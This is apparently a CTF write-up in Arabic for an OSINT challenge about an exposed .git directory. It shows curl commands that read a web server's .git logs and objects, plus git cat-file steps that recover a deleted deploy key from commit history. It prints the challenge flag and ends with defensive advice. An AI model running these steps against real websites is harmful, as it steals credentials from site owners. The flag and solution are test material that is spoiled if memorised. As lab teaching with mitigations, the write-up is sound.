# CloudNimbus — Exposed .git

| التصنيف | الصعوبة | النقاط | الهدف | العلم |
|---|---|:---:|---|---|
| OSINT | متوسط | 250 | http://18.185.109.103:8302/ | `MOI{3xp0s3d_g1t_d1r_l34ks_s3cr3ts}` |

## وصف التحدي
الفريق نشر الموقع مع مجلد `.git` كاملًا. المطلوب استخراج المستودع واستخراج الأسرار من الـ history.

## الفكرة
عند نشر موقع بنسخ مجلد المشروع كما هو، يُنشر معه مجلد `.git` المخفي. هذا المجلد يحوي **كامل تاريخ**
المشروع، لا الحالة الحالية فقط. لذلك فإن سرًّا حُذف لاحقًا يبقى محفوظًا داخل الكائنات (objects)
القديمة. هنا السرّ أُزيل في commit لاحق عنوانه *«Rotate deploy key»*، لكنه ما زال في الـ commit
الذي أضافه.

## خطوات الحل

1. المجلد مكشوف **مع تفعيل فهرسة الدليل** (directory listing) — لا حاجة لتخمين أسماء الكائنات:
   ```bash
   curl -s http://18.185.109.103:8302/.git/
   ```

2. قراءة سجلّ الـ commits كاملًا كنص صريح — أسرع طريق للسرّ:
   ```bash
   curl -s http://18.185.109.103:8302/.git/logs/HEAD
   ```
   ```
   ... commit: Wire up deploy runner config (temp hardcoded API key)   ← 5aa4f4f2
   ... commit: Rotate deploy key: read from env, purge hardcoded secret
   ```
   الرسالتان معًا تؤكّدان أن المفتاح موجود في التاريخ فقط وليس في `HEAD`.

3. سحب الكائن المطلوب وحده وفكّ ضغطه محليًا (بدل تنزيل المستودع بالكامل):
   ```bash
   git init dump && cd dump
   curl -s .../.git/objects/5a/a4f4f2...  -o .git/objects/5a/a4f4f2...
   git cat-file -p 5aa4f4f2...        # commit  -> tree 2c811073
   git cat-file -p 2c811073...        # tree    -> blob d71b323b (config.php)
   git cat-file -p d71b323b...        # blob    -> السرّ
   ```
   السكربت المرفق [`solve.sh`](solve.sh) ينفّذ هذه السلسلة كاملة.

4. داخل `config.php`:
   ```php
   "DEPLOY_API_KEY"  => "MOI{3xp0s3d_g1t_d1r_l34ks_s3cr3ts}",
   ```

## العلم
```
MOI{3xp0s3d_g1t_d1r_l34ks_s3cr3ts}
```

## ملاحظة دفاعية
امنع تقديم `.git/` على مستوى الخادم (nginx: `location ~ /\.git { deny all; }`) وعطّل فهرسة الأدلة،
وانشر عبر بناء نظيف (CI artifact) لا بنسخ مجلد العمل. والأهم: مفتاح تسرّب في التاريخ يُعتبر
مكشوفًا للأبد — الحلّ هو **تدوير المفتاح** لا حذفه من الشيفرة فقط.
